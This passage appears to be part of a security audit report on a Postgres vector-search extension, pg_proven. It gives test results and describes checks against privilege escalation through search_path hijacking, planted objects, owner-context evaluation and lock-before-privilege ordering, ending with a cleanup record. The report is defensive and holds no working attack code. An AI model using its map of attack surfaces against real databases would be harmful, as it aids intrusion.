| T10 | Stack: yes | 3,000,000 AND NOT answers; nesting capped. Memory: no (U10). |
| T11 | Half | Pauses release the runner. A try can hold it for ever (U7); paused workers fill worker slots (U8); 64 shared slots unchanged. |
| T12 | Yes | verify and measure_recall refuse a non-owner on a table with row security. |
| T13 | Yes | `vquery` helpers have `SET search_path = pg_catalog, pg_temp` and qualified names. (Separate cast issue: U6.) |
| T14 | Yes | `proven_rebuild` by a role with no rights: `permission denied` in 7 ms while another session held ACCESS EXCLUSIVE. |
| T15, T16 | Unchanged | Documented, as intended. |
| T17 | No | Fixed in proven_verify only; HIGH in measure_recall and calibrate (U2). |
| `no_relocate` | Yes | `ALTER EXTENSION vector SET SCHEMA xmove`: `Extension "pg_proven" requests no relocation of extension "vector"`. |

## Checked and found sound

- **OwnerContext:** saves and restores user and security context; GUC changes made inside are rolled back (`AtEOXact_GUC(false, nest)`); errors restore through transaction or subtransaction abort (no PG_TRY in pg_proven swallows an error inside it; the drain's catch is a real subtransaction); nested scans of other proven indexes nest correctly; `RestrictSearchPath` uses `GUC_ACTION_SAVE`, allowed in parallel mode. No victim expression runs inside the owner context: the pass's quals are pg_proven's integer comparisons on values computed beforehand.
- **Other evaluation paths:** `FormIndexDatum` only in the rebuild worker (owner context); `index_build_range_scan` only in `ambuild` (Postgres's own owner switch) and `each_table_row`; `exact_distance` and the recheck evaluate the querier's own ORDER BY; `limit_of`/`value_at_start` evaluate the plan's LIMIT and Params. No parallel index scans (`amcanparallel` unset); the drain refuses parallel mode and EvalPlanQual copies. `aminsert`, folds, `grow` and VACUUM read vectors and pages only.
- **Filter columns:** pg_proven's comparisons are on int8 keys; hashes come from built-in or superuser opclass functions. A non-superuser cannot create opclasses, base types or binary-coercible casts; casts from domains are ignored by Postgres.
- **Check functions:** dynamic SQL runs under `pg_catalog, pg_temp`; operators other than the distance are pg_catalog's; `proven_calibrate_text` repeats proven_calibrate's checks, so calling it directly adds nothing; queries cast from text through pgvector's input functions; `calibrate_with` runs only as the owner.
- **Install script 0.3.0:** every pgvector type and operator is `@extschema:vector@`-qualified; pg_proven's own objects are `@extschema@`-qualified; remaining unqualified names are pg_catalog types and operators with an exact pg_catalog match (found first), the extension's own new objects (a planted object of the same name makes the script fail, and Postgres refuses to adopt a non-member object), or `float_ops` (btree family; families need a superuser). Shell operators cannot be adopted either.
- **Reindex worker SQL:** `search_path = ''`, every operator `OPERATOR(pg_catalog.=)`, exact casts; recalibration runs as the owner, read-only, under SRO.
- **vquery depth:** parentheses, lists and `CONTAINS` nesting refused past 64.
- **proven_rebuild, proven_fold, proven_index_info:** privilege checked before the lock.

## Cleanup

The scratch cluster was stopped; `/dev/shm/audit2` and `/root/vecbench/pg-audit2` are removed (I had copied pg-T22's `pg_proven--0.1.0.sql` into the copy only). pg-T23 and every other cluster, port, process and directory were not touched. Nothing was built.
